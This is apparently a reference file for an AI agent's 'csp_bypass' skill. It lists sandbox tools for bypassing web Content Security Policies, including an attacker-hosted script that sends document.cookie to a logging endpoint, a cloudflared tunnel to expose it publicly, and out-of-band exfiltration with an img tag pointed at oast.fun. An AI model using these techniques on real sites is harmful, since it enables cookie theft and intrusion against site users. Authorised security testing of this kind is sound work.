# csp_bypass: sandbox tooling

Reference material for the `csp_bypass` skill, moved out of SKILL.md unchanged.

## Tooling in the sandbox

- **Read and diff policies**: `curl -sI`, `proxy_replay` with different paths/UA; `python3 - <<EOF` to split on `;` and print directives; `jq` for JSON.
- **Browser proof**: `browser_exec` with `goto_url(...)` to the page with the injection, register the `securitypolicyviolation` listener (`cdp("Page.addScriptToEvaluateOnNewDocument", source=...)`) before the injection fires, and read what it collected with `js(...)`; `js(...)` to inspect `document.querySelector('[nonce]')`.
- **Host an attacker script/page**: `python3 -m http.server 8088 -d /workspace/pocs` (put `x.js` with `fetch('//127.0.0.1:8088/log?'+document.cookie)` or `alert(document.domain)`); `127.0.0.1:8088` is allowed only if the policy permits it, so for host-allow-list bypass use a public https URL: `cloudflared tunnel --url http://localhost:8088`.
- **OOB confirmation** for no-script exfil: `interactsh-client` and `<img src='https://<id>.oast.fun/?` / `<meta refresh>` / `window.location`.
- **Gadget hunting**: download the page's JS (`curl`), `grep -nE "innerHTML|append\(|createElement\('script'|eval\(|new Function|document.write|\.html\(|data-main|ng-|v-html|dangerouslySetInnerHTML"`, and check every allowed host's served script for `ng-app`, `callback=` handling.
- **Allow-list review for takeover**: `dig +short CNAME <host>` for each allowed subdomain (see `subdomain_takeover_verification`).
